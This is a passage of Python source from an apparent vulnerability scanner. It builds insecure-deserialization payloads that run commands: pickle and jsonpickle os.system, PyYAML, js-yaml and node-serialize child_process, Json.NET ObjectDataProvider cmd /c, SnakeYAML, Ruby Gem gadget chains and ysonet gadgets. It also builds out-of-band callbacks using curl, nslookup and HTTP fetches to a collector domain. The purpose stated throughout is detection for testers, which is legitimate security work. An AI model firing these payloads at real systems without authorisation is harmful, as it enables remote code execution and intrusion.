
        return results

    def _mutate_integer(self, payload: str) -> Mutations:
        results: Mutations = []
        int_values = [1, 2, 99, 100, 9999]

        for _key_tok, val_tok in self._iter_php_pairs(payload):
            if val_tok["kind"] != "i":
                continue
            m = re.match(r"i:(-?\d+);", payload[val_tok["start"]:val_tok["end"]])
            if not m:
                continue
            original_val = int(m.group(1))
            for new_val in int_values:
                if new_val == original_val:
                    continue
                new_token = f"i:{new_val};"
                mutated = payload[:val_tok["start"]] + new_token + payload[val_tok["end"]:]
                encode_mutated = base64.b64encode(self._php_bytes(mutated)).decode()
                results.append(self._make_payload("modify_integer", None, None, encode_mutated))

        return results
        
        
        
    def __mutated_php_choose(self) -> Mutations:
        results: Mutations = []
        origin = self.vector.get("value", "")
        if self.probe == "flip_boolean":
            results += self.__flip_boolean(origin)
        if self.probe == "modify_integer":
            results += self._mutate_integer(origin)
        if self.probe == "modify_string":
            results += self.__modify_string(origin)
        results += self.__type_juggle(origin)

        return results


    PICKLE_TEST_COMMANDS = TEST_COMMANDS

    class _PickleRCE:
        def __init__(self, command):
            self.command = command

        def __reduce__(self):
            return (os.system, (self.command,))

    class _PickleOOB:
        def __init__(self, url):
            self.url = url

        def __reduce__(self):
            return (urllib.request.urlopen, (self.url,))

    def _mutate_pickle(self) -> Mutations:
        results: Mutations = []
        for cmd in self.PICKLE_TEST_COMMANDS:
            try:
                raw = pickle.dumps(self._PickleRCE(cmd))
            except Exception:
                continue
            b64 = base64.b64encode(raw).decode()
            payload = self._make_payload("pickle_rce", "os.system via __reduce__", cmd, b64)
            payload["note"] = "Payload is a pickled object whose __reduce__ calls os.system(command)"
            results.append(payload)
        return results

    JSONPICKLE_TEST_COMMANDS = TEST_COMMANDS

    def _jsonpickle_reduce(self, func: str, arg: str) -> str:
        import json as _json
        return _json.dumps({"py/reduce": [{"py/function": func}, {"py/tuple": [arg]}]})

    def _mutate_jsonpickle(self) -> Mutations:
        """jsonpickle sink mutations — JSON py/reduce payloads (NOT binary pickle). Local
        command variants to probe in-band, plus a blind OOB variant (urllib) when an OOB
        domain is configured."""
        results: Mutations = []
        for cmd in self.JSONPICKLE_TEST_COMMANDS:
            raw = self._jsonpickle_reduce("os.system", cmd)
            b64 = base64.b64encode(raw.encode()).decode()
            payload = self._make_payload("jsonpickle_rce", "py/reduce:os.system", cmd, b64)
            payload["payload_raw"] = raw
            payload["note"] = "jsonpickle.decode() runs py/reduce [os.system, [cmd]] -> RCE"
            results.append(payload)

        oob_domain = get_oob_domain()
        if oob_domain:
            url = f"http://{oob_domain}/"
            raw = self._jsonpickle_reduce("urllib.request.urlopen", url)
            b64 = base64.b64encode(raw.encode()).decode()
            payload = self._make_payload("jsonpickle_oob", "py/reduce:urllib.urlopen", url, b64)
            payload["payload_raw"] = raw
            payload["note"] = (
                f"Blind OOB canary — jsonpickle.decode() fetches {url}; check the collector "
                "log for a callback on this vector's token"
            )
            results.append(payload)
        return results

    def _mutate_pickle_oob(self) -> Mutations:
        """Blind-confirmation variant: a pickle whose __reduce__ makes the target perform
        an outbound HTTP GET to the OOB collector. For blind sinks where the deserialized
        result never appears in the response, the in-band oracle sees nothing — only a hit
        in the collector log (keyed by this vector's token) proves the pickle ran. No-op
        unless an OOB domain/collector is configured."""
        oob_domain = get_oob_domain()
        if not oob_domain:
            return []
        url = f"http://{oob_domain}/"
        try:
            raw = pickle.dumps(self._PickleOOB(url))
        except Exception:
            return []
        b64 = base64.b64encode(raw).decode()
        payload = self._make_payload("pickle_oob", "urllib.urlopen via __reduce__", url, b64)
        payload["note"] = (
            f"Blind OOB canary — on pickle.loads() the target fetches {url}; check the "
            "collector log for a callback on this vector's token to confirm execution"
        )
        return [payload]


    YAML_TEST_COMMANDS = TEST_COMMANDS

    def _mutate_yaml(self) -> Mutations:
        if "js-yaml" in self.etype.lower() or "js function" in self.etype.lower():
            return self._mutate_yaml_node()
        if "java" in self.etype.lower():
            return self._mutate_yaml_java()
        if "ruby" in self.etype.lower():
            return self._mutate_yaml_ruby()
        return self._mutate_yaml_python()

    def _mutate_yaml_node(self) -> Mutations:
        """js-yaml load() uses DEFAULT_FULL_SCHEMA (unsafe; js-yaml 3.x, or 4.x with the full
        schema) which rebuilds a REAL JS function from !!js/function. The function is not
        self-invoking — a vulnerable app that calls the deserialized value (a plugin/hook/callback
        loader) triggers it. Local command variants to probe in-band, plus a blind OOB canary
        (pure 'http' module) when an OOB domain is configured. safeLoad()/js-yaml>=4 default reject
        !!js/function, so this fires only against the unsafe load() path."""
        # js-yaml rebuilds the function with `new Function(...)`, so it runs in GLOBAL scope where
        # the module-scoped `require` is NOT defined. The canonical js-yaml RCE primitive reaches
        # the loader through `global.process.mainModule.require` instead (bare require() throws
        # ReferenceError and the hook is silently dropped).
        results: Mutations = []
        for cmd in self.NODEJS_TEST_COMMANDS:
            raw = (
                "hook: !<tag:yaml.org,2002:js/function> "
                f'"function(){{ return global.process.mainModule.require(\'child_process\').execSync(\'{cmd}\').toString() }}"'
            )
            b64 = base64.b64encode(raw.encode()).decode()
            payload = self._make_payload("yaml_js_function", "js-yaml !!js/function", cmd, b64)
            payload["payload_raw"] = raw
            payload["note"] = (
                "Requires target to use js-yaml load()/DEFAULT_FULL_SCHEMA (unsafe) AND to invoke "
                "the deserialized function (plugin/hook/callback loader). safeLoad()/js-yaml>=4 reject it. "
                "Uses global.process.mainModule.require (the function runs in new-Function global scope "
                "where bare require is undefined)"
            )
            results.append(payload)

        oob_domain = get_oob_domain()
        if oob_domain:
            url = f"http://{oob_domain}/"
            # .on('error', …) keeps a refused canary connection from crashing the target
            # process (same reason as node_serialize_oob — note 2026-11-22 J).
            raw = (
                "hook: !<tag:yaml.org,2002:js/function> "
                f'"function(){{ return global.process.mainModule.require(\'http\').get(\'{url}\')'
                f'.on(\'error\',function(){{}}); }}"'
            )
            b64 = base64.b64encode(raw.encode()).decode()
            payload = self._make_payload("yaml_js_function_oob", "js-yaml !!js/function: http.get", url, b64)
            payload["payload_raw"] = raw
            payload["note"] = (
                f"Blind OOB canary — js-yaml load() rebuilds the function; when the app invokes it the "
                f"target fetches {url} (pure 'http' module, no shell/curl needed). Check the collector "
                "log for a callback on this vector's token to confirm the sink executed."
            )
            results.append(payload)
        return results

    def _mutate_yaml_python(self) -> Mutations:
        results: Mutations = []
        for cmd in self.YAML_TEST_COMMANDS:
            raw = (
                "!!python/object/apply:os.system\n"
                f"args: ['{cmd}']"
            )
            b64 = base64.b64encode(raw.encode()).decode()
            payload = self._make_payload("yaml_rce", "python/object/apply:os.system", cmd, b64)
            payload["payload_raw"] = raw
            payload["note"] = "Requires target to use yaml.load()/yaml.unsafe_load() without SafeLoader"
            results.append(payload)
        return results + self._mutate_yaml_python_oob()

    def _mutate_yaml_python_oob(self) -> Mutations:
        """Blind-confirmation variant for yaml.load()/unsafe_load(): instead of running a
        local command whose output must surface in the response, it makes the target fetch
        the OOB collector (pure-Python urllib — no curl/wget needed). No-op unless OOB set."""
        oob_domain = get_oob_domain()
        if not oob_domain:
            return []
        url = f"http://{oob_domain}/"
        raw = (
            "!!python/object/apply:urllib.request.urlopen\n"
            f"args: ['{url}']"
        )
        b64 = base64.b64encode(raw.encode()).decode()
        payload = self._make_payload("yaml_oob", "python/object/apply:urllib.request.urlopen", url, b64)
        payload["payload_raw"] = raw
        payload["note"] = (
            f"Blind OOB canary — yaml.load()/unsafe_load() fetches {url}; check the collector "
            "log for a callback on this vector's token to confirm the sink executed"
        )
        return [payload]

    def _mutate_yaml_java(self) -> Mutations:
        oob_domain = get_oob_domain()
        if oob_domain:
            target_url = f"http://{oob_domain}/"
            note = (
                f"SnakeYAML (Java) deserialization confirmation — check {oob_domain}'s "
                "interaction log for an inbound HTTP request. For full RCE, host a malicious "
                "META-INF/services/javax.script.ScriptEngineFactory JAR at that URL "
                "(see CVE-2022-1471 writeups) instead of a plain OOB listener."
            )
        else:
            target_url = "http://YOUR_OOB_DOMAIN.burpcollaborator.net/"
            note = (
                "No OOB domain configured — set 'oob_domain' in config.json (or "
                "ETHICALQUOC_OOB_DOMAIN) to your Interactsh/Burp Collaborator URL to receive "
                "the callback and confirm deserialization"
            )
        raw = (
            "!!javax.script.ScriptEngineManager [\n"
            "  !!java.net.URLClassLoader [[\n"
            f'    !!java.net.URL ["{target_url}"]\n'
            "  ]]\n"
            "]"
        )
        b64 = base64.b64encode(raw.encode()).decode()
        payload = self._make_payload(
            "yaml_rce_java", "javax.script.ScriptEngineManager/URLClassLoader", None, b64
        )
        payload["payload_raw"] = raw
        payload["note"] = note
        return [payload]

    def _mutate_yaml_ruby(self) -> Mutations:
        """Ruby Psych object injection — !ruby/object:OpenStruct with a marker ivar. Valid for
        YAML.unsafe_load()/Psych object mode; produces an echoed #<OpenStruct cmd=...> so the
        oracle sees a behavioral change. A real RCE needs a version-specific Ruby/Gem gadget, so
        per project policy (detect, don't fabricate a non-firing gadget) we stop at object injection."""
        results: Mutations = []
        for cmd in self.YAML_TEST_COMMANDS:
            raw = (
                "--- !ruby/object:OpenStruct\n"
                "table:\n"
                f"  :cmd: {cmd}\n"
            )
            b64 = base64.b64encode(raw.encode()).decode()
            payload = self._make_payload("yaml_ruby_object", "ruby/object:OpenStruct", cmd, b64)
            payload["payload_raw"] = raw
            payload["note"] = (
                "Requires YAML.unsafe_load()/Psych object mode; rebuilds an OpenStruct — "
                "in-band object-injection marker (dynamic-weak at best, no OOB)."
            )
            results.append(payload)

        oob_payload = self._ruby_detection_chain("yaml")
        if oob_payload:
            results.append(oob_payload)
        return results

    # --- Ruby detection (callback) gadget chain -------------------------------
    # Re-implemented from GitHub Security Lab's ruby-unsafe-deserialization
    # (MIT, (c) 2024 GitHub Security Lab; original technique by vakzz). DETECTION
    # variant only: the chain fires on Oj.load / YAML.unsafe_load by inserting a
    # Gem::Requirement into a Hash key -> Array#hash -> Gem::Requirement#hash (the
    # "~>" entry calls .to_s) -> Gem::RequestSet::Lockfile#to_s -> ...IndexSpecification
    # #spec -> Gem::Source#fetch_spec -> Gem::RemoteFetcher (s3 scheme) -> ONE outbound
    # HTTPS GET to the callback host. It STOPS at the fetch, so the only observable
    # effect is a single OOB callback (no command execution) — exactly the detect-only
    # primitive this tool wants, and the first path that lets Ruby reach oob_confirmed.
    # Version-pinned to Ruby <= 3.3.3 (before 3.3 'sorted_requests' was 'sorted'); needs
    # URI loaded (true under Rails) and only fires via UNSAFE load. Works best with a
    # DNS-capable collector (Interactsh/Collaborator): the host label carries the token
    # and a DNS lookup alone confirms, even if the HTTPS handshake to it then fails.
    def _ruby_detection_chain(self, fmt: str):
        oob = get_oob_domain()
        if not oob:
            return None
        host = f"{oob}?"   # trailing '?' required; everything after it becomes the query

        if fmt == "json":
            import json as _json
            chain = {"^#1": [[
                {"^c": "Gem::SpecFetcher"},
                {"^o": "Gem::Requirement", "requirements": [["~>", {
                    "^o": "Gem::RequestSet::Lockfile", "set": {
                        "^o": "Gem::RequestSet", "sorted_requests": [{
                            "^o": "Gem::Resolver::IndexSpecification", "source": {
                                "^o": "Gem::Source", "uri": {
                                    "^o": "URI::HTTP", "host": host, "port": "any",
                                    "scheme": "s3", "path": "/", "user": "any",
                                    "password": "any"}}}]},
                    "dependencies": []}]]}
            ], "any"]}
            raw = _json.dumps(chain)
            tag, desc = "oj_detection_oob", "Oj Gem::Requirement->RemoteFetcher (s3) OOB"
        else:  # yaml
            raw = (
                "---\n"
                "- !ruby/class 'Gem::SpecFetcher'\n"
                "- ? !ruby/object:Gem::Requirement\n"
                "    requirements:\n"
                "    - - \"~>\"\n"
                "      - !ruby/object:Gem::RequestSet::Lockfile\n"
                "        set: !ruby/object:Gem::RequestSet\n"
                "          sorted_requests:\n"
                "          - !ruby/object:Gem::Resolver::IndexSpecification\n"
                "            name: name\n"
                "            source: !ruby/object:Gem::Source\n"
                "              uri: !ruby/object:URI::HTTP\n"
                "                path: \"/\"\n"
                "                scheme: s3\n"
                f"                host: \"{host}\"\n"
                "                port: \"any\"\n"
                "                user: any\n"
                "                password: any\n"
                "              update_cache: true\n"
                "        dependencies: []\n"
                "  : any\n"
            )
            tag, desc = "yaml_detection_oob", "YAML Gem::Requirement->RemoteFetcher (s3) OOB"

        b64 = base64.b64encode(raw.encode()).decode()
        payload = self._make_payload(tag, desc, f"http://{oob}/", b64)
        payload["payload_raw"] = raw
        payload["note"] = (
            f"Blind OOB canary (Ruby <=3.3.3 Gem gadget, detection-only — no RCE): unsafe "
            f"deserialization triggers one outbound fetch to {oob}. Check the collector for a "
            f"callback on this vector's token. NOTE: the chain does HTTPS via Gem::RemoteFetcher, "
            f"so it confirms reliably only with a DNS-capable collector (Interactsh/Collaborator); "
            f"the internal HTTP-only collector may not register it. Re-implemented from GitHub "
            f"Security Lab ruby-unsafe-deserialization (MIT), technique by vakzz."
        )
        return payload


    NODEJS_TEST_COMMANDS = TEST_COMMANDS

    def _mutate_nodejs(self) -> Mutations:
        results: Mutations = []

        if self.probe == "node_serialize":
            bare = (self.vector.get("value") or "").lstrip().startswith("_$$ND_FUNC$$_")

            def _nodejs_marker(body: str) -> str:
                inner = "_$$ND_FUNC$$_function(){" + body + "}()"
                return inner if bare else '{"rce":"' + inner + '"}'

            for cmd in self.NODEJS_TEST_COMMANDS:
                raw = _nodejs_marker(f"require('child_process').exec('{cmd}');")
                b64 = base64.b64encode(raw.encode()).decode()
                payload = self._make_payload("node_serialize_rce", "node-serialize IIFE", cmd, b64)
                payload["payload_raw"] = raw
                payload["note"] = "Requires target to call node-serialize's unserialize() on this JSON"
                results.append(payload)

            oob_domain = get_oob_domain()
            if oob_domain:
                url = f"http://{oob_domain}/"
                # .on('error', …) is required: the canary host resolves (DNS hit is logged) but
                # the TCP connect is usually refused; without a listener Node raises an
                # unhandled 'error' event and the whole target process exits (note 2026-11-22 J).
                inner = (
                    "_$$ND_FUNC$$_function(){"
                    + f"require('http').get('{url}').on('error',function(){{}});"
                    + "}()"
                )
                raw = inner if bare else '{"oob":"' + inner + '"}'
                b64 = base64.b64encode(raw.encode()).decode()
                payload = self._make_payload("node_serialize_oob", "node-serialize IIFE: http.get", url, b64)
                payload["payload_raw"] = raw
                payload["note"] = (
                    f"Blind OOB canary — node-serialize unserialize() runs an HTTP GET to {url} "
                    "(pure 'http' module, no shell/curl needed); check the collector log for a "
                    "callback on this vector's token. This is the ONLY confirmation signal for the "
                    "blind /api/import-async sink (response never reflects the result)."
                )
                results.append(payload)
            return results

        # Preserve the original benign fields and only swap the __proto__ payload, so baseline and
        # mutated requests differ ONLY in the dangerous element. Otherwise a bare {"__proto__":...}
        # body drops the other keys (e.g. theme/lang), the server reshapes its response for a
        # differently-shaped input, and the content-diff oracle mistakes that benign reshape for a
        # strong signal (apples-to-oranges). Falls back to the bare payload if the slot is not a JSON object.
        import json as _json
        attack_proto = {"isAdmin": True, "polluted": True}
        raw = None
        try:
            original = _json.loads(self.vector.get("value") or "")
            if isinstance(original, dict):
                original["__proto__"] = attack_proto
                raw = _json.dumps(original)
        except Exception:
            raw = None
        if raw is None:
            raw = _json.dumps({"__proto__": attack_proto})
        b64 = base64.b64encode(raw.encode()).decode()
        payload = self._make_payload("prototype_pollution", "__proto__ injection", None, b64)
        payload["payload_raw"] = raw
        payload["note"] = "Merge/clone of this JSON into an object may pollute Object.prototype"
        results.append(payload)
        return results


    RUBY_TEST_COMMANDS = TEST_COMMANDS

    def _mutate_ruby(self) -> Mutations:
        results: Mutations = []
        for cmd in self.RUBY_TEST_COMMANDS:
            ruby_script = (
                "require 'base64'; "
                "puts Base64.strict_encode64(Marshal.dump("
                f"Object.new.tap {{ |o| o.instance_variable_set(:@cmd, {cmd!r}) }}"
                "))"
            )
            try:
                result = subprocess.run(
                    ["ruby", "-e", ruby_script],
                    capture_output=True, text=True, timeout=15,
                )
            except (subprocess.SubprocessError, OSError, UnicodeDecodeError):
                results.append({
                    "error": "ruby not found, timed out, or produced undecodable output",
                    "hint": "Install Ruby and ensure 'ruby' is on PATH to generate Marshal payloads",
                    "command": f"ruby -e \"puts Base64.strict_encode64(Marshal.dump(...))\"",
                })
                continue

            if result.returncode != 0 or not result.stdout.strip():
                continue

            b64 = result.stdout.strip()
            payload = self._make_payload("ruby_marshal", "Marshal.dump helper", cmd, b64)
            payload["note"] = ("Generic Marshal object (in-band marker only, no gadget, nothing executes) — "
                               "the OOB detection gadget chains (ruby_marshal_oob) are added separately "
                               "when an OOB domain is set")
            results.append(payload)

        results.extend(self._mutate_ruby_marshal_oob())
        return results

    # --- Ruby Marshal detection (callback) gadget chains ----------------------
    # Generated by the UNMODIFIED scripts of GitHubSecurityLab/ruby-unsafe-deserialization
    # (MIT) vendored under tools/ruby/ — see tools/ruby/SOURCE.md. Only the `url = "..."`
    # line of an in-memory copy is replaced; only the first hex line the script prints (the
    # detection chain) is used, the RCE chain it may also print is discarded. On load the
    # chain makes the target resolve/fetch the callback host via Gem::RemoteFetcher and stops
    # there (lookup-type canary, like oj/yaml_detection_oob). Both variants are always sent:
    # the tool cannot know the target's Ruby version, and a chain that does not fit simply
    # does not fire (no callback -> nothing reported).
    RUBY_MARSHAL_DETECTION_SCRIPTS = (
        # (label, path under tools/ruby, Ruby versions it fired on in the 2026-11-28 test matrix)
        ("3.2.4", "marshal/3.2.4/marshal-rce-ruby-3.2.4.rb", "Ruby 3.2.x"),
        ("3.4-rc", "marshal/3.4-rc/marshal-rce-ruby-3.4-rc.rb",
         "Ruby 3.2.x-3.3.x (target must have net/http loaded)"),
    )
    _RUBY_URL_LINE = re.compile(rb'^url\s*=\s*"[^"]*"', re.M)
    _RUBY_HEX_LINE = re.compile(rb'^[0-9a-f]{40,}\r?$', re.M)
    _NEUTRAL_CWD = os.path.abspath(os.sep)

    def _mutate_ruby_marshal_oob(self) -> Mutations:
        oob = get_oob_domain()
        base_dir = get_tool_path("ruby_gadgets")
        if not oob or not base_dir:          # no OOB configured, or tool disabled ("")
            return []
        callback = f"{oob.strip().rstrip('/')}/x.rz"   # chain appends '?'; no query allowed
        results: Mutations = []
        for label, rel_path, scope in self.RUBY_MARSHAL_DETECTION_SCRIPTS:
            script_path = os.path.join(base_dir, rel_path)
            try:
                with open(script_path, "rb") as f:
                    source = f.read()
            except OSError:
                results.append({
                    "error": f"Ruby gadget script not found: {script_path}",
                    "hint": "Restore tools/ruby/ (see tools/ruby/SOURCE.md) or set tools.ruby_gadgets in config.json",
                })
                continue
            if len(self._RUBY_URL_LINE.findall(source)) != 1:
                results.append({
                    "error": f"Unexpected Ruby gadget script layout (no single `url = \"...\"` line): {script_path}",
                    "hint": "The vendored script changed — re-copy the version listed in tools/ruby/SOURCE.md",
                })
                continue
            script = self._RUBY_URL_LINE.sub(f'url = "{callback}"'.encode(), source, count=1)
            try:
                # cwd = filesystem root (bug Q, 2026-11-29): the upstream script calls
                # Gem::RequestSet::Lockfile.new('','',''), which stores paths derived from the
                # process's working directory (@gem_deps_file/@gem_deps_dir) inside the payload.
                # Run from the tool dir and the tester's local path (possibly a username) was
                # shipped to the target. "/" (or "C:\") carries no user/project information.
                result = subprocess.run(["ruby", "-ruri", "-"], input=script,
                                        capture_output=True, timeout=30,
                                        cwd=self._NEUTRAL_CWD)
            except (subprocess.SubprocessError, OSError):
                results.append({
                    "error": "ruby not found or timed out while generating the Marshal detection chain",
                    "hint": "Install Ruby and ensure 'ruby' is on PATH",
                })
                continue
            hex_lines = self._RUBY_HEX_LINE.findall(result.stdout)
            if result.returncode != 0 or not hex_lines:
                results.append({
                    "error": f"Ruby gadget script {rel_path} failed (exit {result.returncode})",
                    "hint": result.stderr.decode("utf-8", "replace").strip()[-300:],
                })
                continue
            raw = bytes.fromhex(hex_lines[0].strip().decode())     # first hex line = detection chain
            b64 = base64.b64encode(raw).decode()
            payload = self._make_payload("ruby_marshal_oob", f"GitHubSecurityLab Marshal detection ({label})",
                                         f"fetch {callback}", b64)
            payload["note"] = (
                f"Blind OOB canary (detection-only Marshal gadget chain, fires on {scope}): on "
                f"Marshal.load the target resolves/fetches {callback} via Gem::RemoteFetcher. Check "
                f"the collector for a callback on this vector's token. The fetch uses HTTPS, so it "
                f"confirms via DNS — needs a DNS-capable collector (subdomain-form OOB domain). "
                f"Generated by GitHubSecurityLab ruby-unsafe-deserialization (MIT), unmodified."
            )
            results.append(payload)
        return results

    OJ_TEST_COMMANDS = TEST_COMMANDS

    def _mutate_oj(self) -> Mutations:
        """Oj.load(mode: :object) sink — emit Oj object-mode JSON (^o key) that rebuilds an
        object with a marker ivar. This is the format the Oj sink actually parses; binary
        Marshal would just raise a parse error -> 500 (which the control probe downgrades).
        A real RCE needs a version-specific Oj/Gem gadget, so per project policy we stop at
        object injection rather than fabricate a non-firing gadget."""
        import json as _json
        results: Mutations = []
        for cmd in self.OJ_TEST_COMMANDS:
            raw = _json.dumps({"^o": "Object", "@cmd": cmd})
            b64 = base64.b64encode(raw.encode()).decode()
            payload = self._make_payload("oj_object", "Oj ^o Object injection", cmd, b64)
            payload["payload_raw"] = raw
            payload["note"] = (
                "Oj.load(mode: :object) rebuilds {^o:Object,@cmd}; valid Oj object-mode JSON "
                "(not Marshal) — in-band object-injection marker (dynamic-weak at best, no OOB)."
            )
            results.append(payload)

        oob_payload = self._ruby_detection_chain("json")
        if oob_payload:
            results.append(oob_payload)
        return results


    YSONET_PATH = get_tool_path("ysonet")

    DOTNET_TEST_COMMANDS = TEST_COMMANDS

    # Gadget names + formatter support verified against ysonet v2026.9.2
    # (`ysonet.exe --category=formatter=Json.NET` / `--list gadgets`). The loop below pairs ONE
    # resolved formatter with every gadget and silently skips combos ysonet rejects, so the list
    # must cover both the BinaryFormatter path (viewstate/dotnet_deser probes) and the Json.Net
    # path (jsonnet / "$type" sink). Columns = verified-supported formatters in v2026.9.2.
    DOTNET_GADGETS = [
        "TypeConfuseDelegate",            # BinaryFormatter / LosFormatter / SoapFormatter (NOT Json.Net)
        "ActivitySurrogateSelector",      # BinaryFormatter family (NOT Json.Net)
        "PSObject",                       # BinaryFormatter / LosFormatter / NetDataContract / Soap (NOT Json.Net)
        "ObjectDataProvider",             # Json.Net / Xaml / many (NOT BinaryFormatter); classic WPF -> .NET Framework
        "WindowsIdentity",                # BOTH BinaryFormatter and Json.Net; Windows targets
        "TextFormattingRunProperties",    # BOTH BinaryFormatter and Json.Net; ships Microsoft.PowerShell.Editor.dll
    ]

    # OOB exec canaries = DOTNET_GADGETS minus ActivitySurrogateSelector (bug K, 2026-11-24; fixed
    # 2026-12-01): its ysonet catalog input is "None" in all 3 variants — it ignores -c and runs the
    # bundled ExploitClass, so `curl/nslookup <token>` never reaches the target and the attempt is a
    # wasted request. (It stays in DOTNET_GADGETS for the in-band branch — see note.md.)
    DOTNET_OOB_EXEC_GADGETS = [g for g in DOTNET_GADGETS if g != "ActivitySurrogateSelector"]

    DOTNET_FORMATTER_MAP = {
        "binaryformatter": "BinaryFormatter",
        "objectstateformatter": "ObjectStateFormatter",
        "losformatter": "LosFormatter",
        "netdatacontractserializer": "NetDataContractSerializer",
        # Json.NET (Newtonsoft TypeNameHandling, the "$type" sink) — ysonet generates it via -f Json.Net,
        # which also reaches .NET Core targets (unlike the hand-built WPF ObjectDataProvider gadget).
        "json.net": "Json.Net",
        "typenamehandling": "Json.Net",
    }

    def _resolve_dotnet_formatter(self) -> str:
        if self.probe == "jsonnet":
            return "Json.Net"  # $type sink -> ysonet -f Json.Net
        for kw, formatter in self.DOTNET_FORMATTER_MAP.items():
            if kw in self.etype.lower():
                return formatter
        return "BinaryFormatter"

    def _run_ysonet(self, formatter: str, gadget: str, command: str) -> str | None:
        try:
            cmd = [
                self.YSONET_PATH,
                "-f", formatter,
                "-g", gadget,
                "-c", command,
                "-o", "base64",
            ]
            result = subprocess.run(cmd, capture_output=True, text=True, timeout=15)
            if result.returncode == 0 and result.stdout.strip():
                return result.stdout.strip()
            return None
        except subprocess.TimeoutExpired:
            print(f"[!] Timeout: {gadget}")
            return None
        except (subprocess.SubprocessError, OSError, UnicodeDecodeError) as e:
            print(f"[!] Could not run ysonet: {e}")
            return None

    def _mutate_dotnet_viewstate(self) -> Mutations:
        results: Mutations = []
        formatter = self._resolve_dotnet_formatter()

        if not os.path.exists(self.YSONET_PATH):
            return [{
                "error": "ysonet not found",
                "hint": f"Download from https://github.com/irsdl/ysonet/releases and place ysonet.exe at: {self.YSONET_PATH}",
                "command": f"ysonet.exe -f {formatter} -g TypeConfuseDelegate -c 'id' -o base64",
            }]

        for gadget in self.DOTNET_GADGETS:
            for cmd in self.DOTNET_TEST_COMMANDS:
                b64 = self._run_ysonet(formatter, gadget, cmd)
                if b64:
                    payload = self._make_payload("dotnet_deser", f"{formatter}/{gadget}", cmd, b64)
                    payload["note"] = "For ViewState, target must have MAC validation disabled or key must be known/leaked"
                    results.append(payload)

        if not results:
            return [{
                "error": "ysonet found but could not execute any gadget",
                "hint": "Check that the .NET runtime/mono is available to run ysonet.exe",
                "command": f"{self.YSONET_PATH} -f {formatter} -g {self.DOTNET_GADGETS[0]} -c 'id' -o base64",
            }]

        return results

    def _mutate_dotnet_jsonnet(self) -> Mutations:
        results: Mutations = []
        for cmd in self.DOTNET_TEST_COMMANDS:
            raw = (
                '{"$type":"System.Windows.Data.ObjectDataProvider, PresentationFramework, '
                'Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",'
                '"MethodName":"Start",'
                '"MethodParameters":{"$type":"System.Collections.ObjectModel.ObservableCollection`1'
                '[[System.String, mscorlib]], System.ObjectModel",'
                f'"$values":["cmd","/c {cmd}"]}},'
                '"ObjectInstance":{"$type":"System.Diagnostics.Process, System"}}'
            )
            b64 = base64.b64encode(raw.encode()).decode()
            payload = self._make_payload("jsonnet_typeconfusion", "ObjectDataProvider", cmd, b64)
            payload["payload_raw"] = raw
            payload["note"] = (
                "Requires target to use TypeNameHandling.All/Objects/Auto with a weakly-typed "
                "property, AND target must run classic .NET Framework (PresentationFramework is "
                "preloaded in its GAC by default). Does NOT work against .NET Core/.NET 5+ "
                "targets — no GAC, WPF assemblies are not bundled unless explicitly referenced."
            )
            results.append(payload)
        return results

    # Callback commands for the .NET OOB canaries (same template-list pattern as Java's
    # RCE_ESCALATION_OOB_COMMANDS). curl.exe only ships with Windows 10 1803+/Server 2019+,
    # so legacy .NET Framework hosts (Server 2012/2016, Win7) fail `cmd /c curl` BEFORE any
    # DNS lookup. nslookup exists on every Windows version and the DNS query for
    # <token>.<domain> alone is what the collector logs (verified 2026-11-24, note.md).
    DOTNET_OOB_COMMANDS = [
        "curl {url}",
        "nslookup {host}",
    ]

    @staticmethod
    def _oob_dns_host(oob_domain: str) -> str:
        """The bare DNS name to look up, or '' when the OOB address can't carry its token in
        a DNS query (path form like '127.0.0.1:9000/<token>' or 'host/<token>' — the token
        lives in the URL path, which nslookup never sends)."""
        d = (oob_domain or "").strip().rstrip("/")
        if not d or "/" in d or ":" in d:
            return ""
        labels = d.split(".")
        if len(labels) == 4 and all(lbl.isdigit() for lbl in labels):
            return ""
        return d

    def _dotnet_oob_commands(self, oob_domain: str) -> list:
        url = f"http://{oob_domain}/"
        host = self._oob_dns_host(oob_domain)
        cmds = []
        for tpl in self.DOTNET_OOB_COMMANDS:
            if "{host}" in tpl and not host:
                continue
            cmds.append(tpl.format(url=url, host=host))
        return cmds

    def _mutate_dotnet_oob(self) -> Mutations:
        """Blind-confirmation variant for .NET deserialization: emit gadget payloads whose command
        makes the target fetch the OOB collector over HTTP (token carried in the URL path), so a
        blind sink whose result never appears in the response can still be confirmed by a callback.
        No-op unless an OOB domain is configured. Mirrors the Java/Node OOB canaries — without this,
        .NET only ran local commands (id/whoami) whose output goes nowhere the tool can observe, so
        OOB could never confirm. Two sources: a hand-built Json.NET $type ObjectDataProvider gadget
        (classic .NET Framework only — WPF in the GAC) and, when ysonet.exe is vendored, ysonet-built
        gadgets (which can target .NET Core). Live strong-confirmation needs a reachable collector and
        a gadget compatible with the target runtime."""
        oob_domain = get_oob_domain()
        if not oob_domain:
            return []
        url = f"http://{oob_domain}/"
        commands = self._dotnet_oob_commands(oob_domain)
        results: Mutations = []
        formatter = self._resolve_dotnet_formatter()
        if formatter == "Json.Net":
            for command in commands:
                results.extend(self._dotnet_jsonnet_oob_payload(url, command))

        if os.path.exists(self.YSONET_PATH):
            for gadget in self.DOTNET_OOB_EXEC_GADGETS:
                for command in commands:
                    kind = "dns" if command.startswith("nslookup") else "http"
                    b64 = self._run_ysonet(formatter, gadget, command)
                    if b64:
                        payload = self._make_payload("dotnet_ysonet_oob", f"{formatter}/{gadget}: {kind} callback", command, b64)
                        payload["note"] = (
                            f"Blind OOB canary via ysonet ({command.split()[0]}) — check {oob_domain}'s collector "
                            "log for an inbound callback on this vector's token to confirm the gadget executed on the target."
                        )
                        results.append(payload)
            results.extend(self._dotnet_lookup_oob_payloads(formatter, oob_domain))
        return results

    # Lookup-only .NET canaries (2026-12-01) — the .NET counterpart of Java's URLDNS: deserializing
    # them makes the target RESOLVE (and try to reach) the token host without creating any process,
    # so they still confirm a sink where the exec canaries stay silent (process creation blocked by
    # AppLocker / an IIS sandbox, no curl.exe on Server 2012/2016). From the ysonet catalog
    # (2026-12-01 compatibility matrix, note.md): both are "Built in", Kind "Network", and both were
    # verified to call out on a real .NET Framework 4.8.1 sink (note.md 2026-12-01):
    #   ObjRef                   — .NET Remoting URL (tcp://host:port/uri, the form ysoserial.net
    #                              documents). BF/Los only.
    #   WbemClassObjectUnmarshal — bare host; native CoUnmarshalInterface resolves it and calls RPC
    #                              :135, unauthenticated. BF/Json.NET/Los/NDCS.
    # FileSystemInfo (UNC path with a '~' short-name component) was tried and REMOVED (user,
